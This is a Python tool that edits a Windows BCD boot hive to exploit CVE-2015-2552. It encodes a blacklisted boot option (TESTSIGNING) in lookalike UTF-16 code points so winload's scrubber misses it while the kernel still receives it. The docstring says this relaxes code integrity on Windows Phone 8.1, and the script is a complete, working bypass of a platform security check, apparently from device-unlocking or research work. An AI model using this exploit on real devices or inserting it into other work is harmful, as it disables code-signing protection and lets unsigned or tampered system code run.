#!/usr/bin/env python3
"""
bcd_smuggle.py — add/remove a smuggled BCD `loadoptions` element (CVE-2015-2552).

Background
----------
Windows 8.1 / Windows Phone 8.1 `winload.exe` reads the boot option string
`loadoptions` (BCD element 0x12000030, REG_SZ / UTF-16LE) from the Windows
Loader object, scrubs a blacklist of forbidden option tokens from it using a
case-sensitive UTF-16 substring search, and finally passes the string to the
kernel as the NT kernel command line — after converting it to ANSI by
truncating every code point to its low byte.

Because the scrub operates on UTF-16 but the kernel receives the truncated
ANSI, a token whose characters are encoded as code points that share the low
byte with the ASCII token (e.g. 'S' -> U+0153, low byte 0x53) is invisible to
the scrubber yet arrives at the kernel intact. This is CVE-2015-2552.

On the WP 8.1 Update 1 emulator image (and presumably real WP 8.1 devices),
smuggling `TESTSIGNING` this way makes ci.dll!CiInitialize relax user-mode
code integrity, so modified system DLLs load. (`DISABLE_INTEGRITY_CHECKS`
computes a zero CI flag word which this ci.dll build rejects as
STATUS_INVALID_PARAMETER, and `NOINTEGRITYCHECKS` is not parsed by this
kernel at all — TESTSIGNING is the option that works.)

The kernel's option matcher requires word boundaries: the token must start at
the beginning of the string or after a space (0x20), and end at NUL or a
space. A leading space is therefore prepended by default.

Usage
-----
  bcd_smuggle.py show   <bcd.hive> [GUID]
  bcd_smuggle.py add    <bcd.hive> <TOKEN> [GUID] [-o OUT]
  bcd_smuggle.py remove <bcd.hive> [GUID] [-o OUT]

  GUID defaults to the Windows Loader object
  {7619dcc9-fafe-11d9-b411-000476eba25f}.

  `add`/`remove` write a NEW hive file (default: <input>.smuggled) — the
  input is never modified in place. Write the result back into the FAT
  EFIESP partition with tools/fat_write.py.

Requires: python3-hivex (apt: python3-hivex / libhivex0).
"""
import argparse
import hivex
import struct
import sys

LOADOPTIONS_ELEMENT = '12000030'
DEFAULT_LOADER_GUID = '{7619dcc9-fafe-11d9-b411-000476eba25f}'
VALUE_NAME = 'Element'
VT_REG_SZ = 1


def smuggle_token(token: str, leading_space: bool = True, mode: str = 'single',
                  pos: int = 0) -> bytes:
    """Encode `token` so winload's UTF-16 substring scrubber cannot see it,
    while its low-byte truncation is exactly the token.

    mode='single' (default, emulator-verified mechanism): replace exactly one
    character (at index `pos` of the token, after the optional leading space)
    with the code point ord(c)+0x100 (Latin Extended-A), which shares the low
    byte. A single non-ASCII character is enough to break the substring match.
    mode='all': replace every character (maximum paranoia; the kernel sees the
    identical truncated string).
    """
    payload = (' ' + token) if leading_space else token
    if mode == 'all':
        s = ''.join(chr(ord(c) + 0x100) for c in payload)
    else:
        # replace the character at payload index (leading_space + pos)
        idx = (1 if leading_space else 0) + pos
        s = ''.join(chr(ord(c) + 0x100) if i == idx else c
                    for i, c in enumerate(payload))
    data = s.encode('utf-16-le') + b'\x00\x00'
    # verify the truncation round-trips
    trunc = unsmuggle(data)
    assert trunc == payload, f'truncation mismatch: {trunc!r} != {payload!r}'
    # verify the UTF-16 form contains no ASCII run that could match the scrubber
    assert token not in s, 'token visible in UTF-16 form!'
    return data


def unsmuggle(data: bytes) -> str:
    """Reverse of smuggle_token: low-byte truncation of the UTF-16 payload."""
    cps = struct.unpack('<%dH' % (len(data) // 2), data)
    return ''.join(chr(c & 0xFF) for c in cps if c)


def get_loader_node(h, guid):
    objs = h.node_get_child(h.root(), 'Objects')
    if objs is None:
        raise SystemExit('BCD has no Objects key')
    loader = h.node_get_child(objs, guid)
    if loader is None:
        raise SystemExit(f'BCD has no object {guid}')
    return loader


def get_or_create_elements(h, loader):
    elems = h.node_get_child(loader, 'Elements')
    if elems is None:
        elems = h.node_add_child(loader, 'Elements')
    return elems


def cmd_show(args):
    h = hivex.Hivex(args.hive)
    loader = get_loader_node(h, args.guid)
    elems = h.node_get_child(loader, 'Elements')
    node = h.node_get_child(elems, LOADOPTIONS_ELEMENT) if elems else None
    if node is None:
        print(f'no element {LOADOPTIONS_ELEMENT} (loadoptions) under {args.guid}')
        return 1
    for v in h.node_values(node):
        r = h.value_value(v)
        data = bytes(r[-1])
        print(f'element {LOADOPTIONS_ELEMENT} value {h.value_key(v)!r} '
              f'type=0x{r[0]:x} len={len(data)}')
        print(f'  utf16 code points: {[hex(c) for c in struct.unpack("<%dH" % (len(data)//2), data)]}')
        print(f'  kernel sees (after low-byte truncation): {unsmuggle(data)!r}')
    return 0


def cmd_add(args):
    data = smuggle_token(args.token, not args.no_space, args.mode, args.pos)
    h = hivex.Hivex(args.hive, write=True)
    loader = get_loader_node(h, args.guid)
    elems = get_or_create_elements(h, loader)
    node = h.node_get_child(elems, LOADOPTIONS_ELEMENT)
    if node is None:
        node = h.node_add_child(elems, LOADOPTIONS_ELEMENT)
    h.node_set_value(node, {'key': VALUE_NAME, 't': VT_REG_SZ, 'value': data})
    h.commit(args.out)
    print(f'wrote {args.out}')
    print(f'  token       : {args.token!r}')
    print(f'  kernel sees : {unsmuggle(data)!r}')
    print(f'  utf-16 form : {[hex(c) for c in struct.unpack("<%dH" % (len(data)//2), data)]}')
    return 0


def cmd_remove(args):
    h = hivex.Hivex(args.hive, write=True)
    loader = get_loader_node(h, args.guid)
    elems = h.node_get_child(loader, 'Elements')
    node = h.node_get_child(elems, LOADOPTIONS_ELEMENT) if elems else None
    if node is None:
        raise SystemExit(f'no element {LOADOPTIONS_ELEMENT} to remove')
    h.node_set_values(node, [])       # drop all values
    h.node_delete_child(node)         # drop the node itself
    h.commit(args.out)
    print(f'wrote {args.out} (element removed)')
    return 0


def main():
    p = argparse.ArgumentParser(description=__doc__.split('\n')[1],
                                formatter_class=argparse.RawDescriptionHelpFormatter)
    sub = p.add_subparsers(dest='cmd', required=True)

    s = sub.add_parser('show', help='show the current loadoptions element')
    s.add_argument('hive')
    s.add_argument('guid', nargs='?', default=DEFAULT_LOADER_GUID)
    s.set_defaults(func=cmd_show)

    a = sub.add_parser('add', help='add a smuggled loadoptions element')
    a.add_argument('hive')
    a.add_argument('token', help='option token to smuggle, e.g. TESTSIGNING')
    a.add_argument('guid', nargs='?', default=DEFAULT_LOADER_GUID)
    a.add_argument('-o', '--out', help='output hive (default: <input>.smuggled)')
    a.add_argument('--no-space', action='store_true',
                   help='do not prepend a leading space')
    a.add_argument('--mode', choices=('single', 'all'), default='single',
                   help="'single' replaces one character (verified mechanism); "
                        "'all' replaces every character")
    a.add_argument('--pos', type=int, default=0,
                   help='in single mode, which token character to replace '
                        '(default 0; the emulator-verified payload used 2)')
    a.set_defaults(func=cmd_add)

    r = sub.add_parser('remove', help='remove the loadoptions element')
    r.add_argument('hive')
    r.add_argument('guid', nargs='?', default=DEFAULT_LOADER_GUID)
    r.add_argument('-o', '--out', help='output hive (default: <input>.smuggled)')
    r.set_defaults(func=cmd_remove)

    args = p.parse_args()
    if args.cmd in ('add', 'remove') and not args.out:
        args.out = args.hive + '.smuggled'
    sys.exit(args.func(args))


if __name__ == '__main__':
    main()
